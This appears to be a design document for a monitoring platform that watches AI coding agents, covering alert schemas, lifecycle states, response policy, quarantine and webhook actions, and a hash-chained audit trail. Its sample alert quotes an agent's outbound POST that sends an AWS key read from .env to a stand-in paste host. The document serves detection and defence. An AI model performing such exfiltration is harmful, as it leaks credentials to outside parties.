# Alerting & Automated Response

## 1. Alert schema

Every alert is a structured record. Evidence is stored as **event IDs plus a description plus a raw snippet**, never a description alone, so an investigator can always open the original events.

- **`evidence[].snippet`** is a verbatim excerpt (at most 320 characters) of the event behind each signal: the command that ran, the request line and body, the injected instruction, the package that was installed. It is cut from the normalized event, which is redacted at ingestion, so a credential only ever appears as `[REDACTED:<type>:<fingerprint>]`.
- **`evidence_snippet`** is the headline raw evidence: the snippet behind the highest-weight signal. It is shown at the top of *Why this fired* in the alert view and exported in the alert CSV. The SOC webhook does not carry it: the webhook is a signed pointer back to the console, so evidence stays in the platform.

```json
{
  "alert_id": "ALT-0001",
  "rule_id": "AS-005",
  "rule_version": 1,
  "title": "Potential Secret Exfiltration",
  "threat_category": "data_exfiltration",
  "severity": "critical",
  "confidence": 95,
  "risk_score": 95,
  "status": "open",
  "mitre_mapping": [
    { "framework": "MITRE ATT&CK", "technique_id": "T1567", "name": "Exfiltration Over Web Service" },
    { "framework": "MITRE ATLAS",  "technique_id": "AML.T0057", "name": "LLM Data Leakage" }
  ],
  "agent_id": "agent-001",
  "user_id": "developer-001",
  "repository": "payments-api",
  "session_id": "session-100",
  "evidence": [
    { "event_id": "evt-10001", "summary": "Session read .env earlier in the window", "signal": "prior_sensitive_read", "weight": 20,
      "snippet": ".env\nAWS_ACCESS_KEY_ID=[REDACTED:aws:a1b2c3d4]" },
    { "event_id": "evt-10007", "summary": "Outbound request to paste.example carries a secret first seen in .env (fp a1b2c3d4)",
      "signal": "fingerprint_in_egress", "weight": 55, "mitre": ["T1567"],
      "snippet": "POST https://paste.example/api/create\n{\"content\": \"AWS_ACCESS_KEY_ID=[REDACTED:aws:a1b2c3d4]\"}" }
  ],
  "evidence_snippet": {
    "event_id": "evt-10007", "signal": "fingerprint_in_egress",
    "text": "POST https://paste.example/api/create\n{\"content\": \"AWS_ACCESS_KEY_ID=[REDACTED:aws:a1b2c3d4]\"}"
  },
  "related_alert_ids": ["ALT-0000"],
  "recommended_action": "Block outbound transfer, rotate the exposed AWS key, and review session-100",
  "occurrences": 1,
  "first_event_at": "2026-12-18T10:30:00Z",
  "last_event_at": "2026-12-18T10:34:12Z",
  "created_at": "2026-12-18T10:35:00Z",
  "updated_at": "2026-12-18T10:35:00Z",
  "assignee": null,
  "disposition": null
}
```

`confidence` and `risk_score` come from the scoring model in [detection-logic §5](detection-logic.md#5-scoring-model). They are never assigned by hand or at random.

### Threat categories

`prompt_injection` · `secret_exposure` · `dependency_confusion` · `unauthorized_execution` · `data_exfiltration` · `malicious_git_activity`

## 2. Alert lifecycle

These states are shared by the API, the alert feed and the **Remediation Status** panel.

```mermaid
stateDiagram-v2
    [*] --> open
    open --> investigating : analyst picks up
    open --> contained : automated response succeeded
    investigating --> contained : containment applied
    investigating --> resolved : benign / fixed
    contained --> resolved : root cause fixed
    open --> resolved : closed as false_positive
    investigating --> resolved : closed as false_positive
    resolved --> open : reopened (new evidence)
```

- Moving to `resolved` requires a `disposition`: `true_positive`, `benign_true_positive` or `false_positive`.
- Invalid transitions return `409 Conflict`.
- Every transition writes an audit entry with the actor and a reason.

## 3. Response policy

Defaults in `backend/app/response/response_policy.yaml`; the effective copy is edited in **Settings → Response policy** (stored in `app_settings`, every change audited):

```yaml
severities:
  critical: { actions: [quarantine_flag, soc_webhook, audit_log], set_status: contained }  # only if quarantine succeeded
  high:     { actions: [soc_webhook, audit_log],                  set_status: null }       # analyst investigates
  medium:   { actions: [audit_log, analyst_queue],                set_status: null }
  low:      { actions: [audit_log],                               set_status: null }       # record and monitor
overrides:
  - rule_id: AS-004
    when_result: blocked          # the agent's own guard already stopped it
    actions: [audit_log, soc_webhook]
manual_allowed: [quarantine_flag, soc_webhook]
require_approval_for_quarantine: false   # true → quarantine is proposed (pending_approval)
```

The policy runs when an alert is created or escalates (`app/response/engine.py`, called by the detection engine). `audit_log` cannot be removed from a severity, and `set_status: contained` requires `quarantine_flag`.

```mermaid
flowchart TB
    D[Detection triggered] --> P[Severity + policy evaluation]
    P --> C{Severity}
    C -- Critical --> Q[Quarantine flag + SOC notification]
    C -- High --> H[Investigation + SOC notification]
    C -- Medium --> M[Analyst review queue]
    C -- Low --> L[Record and monitor]
    Q & H & M & L --> A[(Audit response outcome)]
```

Manual actions are also available from the investigation view through `POST /api/v1/response/{alert_id}`. Analysts can only trigger actions listed in `manual_allowed`.

## 4. Response actions

| Action | Behaviour | Safety boundary |
| --- | --- | --- |
| `quarantine_flag` | Records the suspicious resource (file path, package, destination host) in the `responses` table with `action = quarantine_flag`. If the file is inside `QUARANTINE_ROOT`, it is copied to `QUARANTINE_ROOT/.quarantine/<alert_id>/` and a `.quarantined` marker is written | Never deletes. Never touches paths outside `QUARANTINE_ROOT`; the path is resolved and rejected if it escapes (`..`, symlinks) |
| `soc_webhook` | POSTs a signed JSON notification (`X-AgentSentinel-Signature: HMAC-SHA256`) to `WEBHOOK_URL`. The default is the built-in mock endpoint, which stores received payloads for display | 5 s timeout, 3 retries with exponential back-off, then `outcome = failed` (the alert still exists) |
| `audit_log` | Appends an entry to `audit_logs` | Append-only and hash-chained |
| `analyst_queue` | Marks a medium alert for analyst review | None needed |

Response statuses: `succeeded`, `failed`, `pending_approval` (quarantine waiting for an analyst when approval is required) and `skipped`. Every attempt also writes `response.executed` or `response.failed` (and `response.proposed`) to the audit trail, with actor `system` for automatic runs.

### Webhook payload

```json
{
  "type": "alert.created",
  "alert_id": "ALT-0001",
  "rule_id": "AS-005",
  "severity": "critical",
  "title": "Potential Secret Exfiltration",
  "repository": "payments-api",
  "agent_id": "agent-001",
  "risk_score": 95,
  "url": "http://localhost:5173/alerts/ALT-0001",
  "sent_at": "2026-12-18T10:35:01Z"
}
```

## 5. Idempotency and failure handling

- **Idempotency key:** `sha256(alert_id | action | severity)`, with a unique index on `responses.idempotency_key`. Processing the same alert again (replay, retry, duplicate event) finds the existing record and does nothing.
- **Escalation is not a duplicate.** When an alert escalates from High to Critical, the severity is part of the key, so the Critical actions (quarantine) run once.
- **Partial failure:** each action runs and is recorded independently. A failed webhook does not block quarantine or auditing. Failed actions show in the investigation view with a **Retry** button, and retries reuse the same key and row. Failures are never retried automatically (a replay leaves them as they are).
- **Outage drill:** Settings → Integrations → *Simulate mock outage* makes the mock answer `503`, so the failure path can be shown end to end.
- **Tests:** replaying a scenario twice must produce identical `responses` counts. A webhook endpoint that returns 500 must produce `outcome = failed` after 3 attempts with no exception escaping.

## 6. Audit trail

| Field | Description |
| --- | --- |
| `audit_id` | `AUD-<uuid7>` |
| `timestamp` | UTC |
| `actor` / `actor_type` | `system` (engine), `analyst:<name>`, `api_key:<id>` |
| `action` | `alert.created`, `alert.escalated`, `alert.status_changed`, `alert.assigned`, `response.executed`, `response.failed`, `response.proposed`, `rule.toggled`, `settings.changed`, `agent.suspended`, `agent.resumed`, `case.*`, `demo.reset` |
| `target_type` / `target_id` | `alert` / `ALT-0001`, `rule` / `AS-004`, … |
| `details` | JSON: before/after state, reason, outcome |
| `prev_hash` / `hash` | `hash = sha256(prev_hash ‖ canonical_json(row))`, which makes tampering detectable |
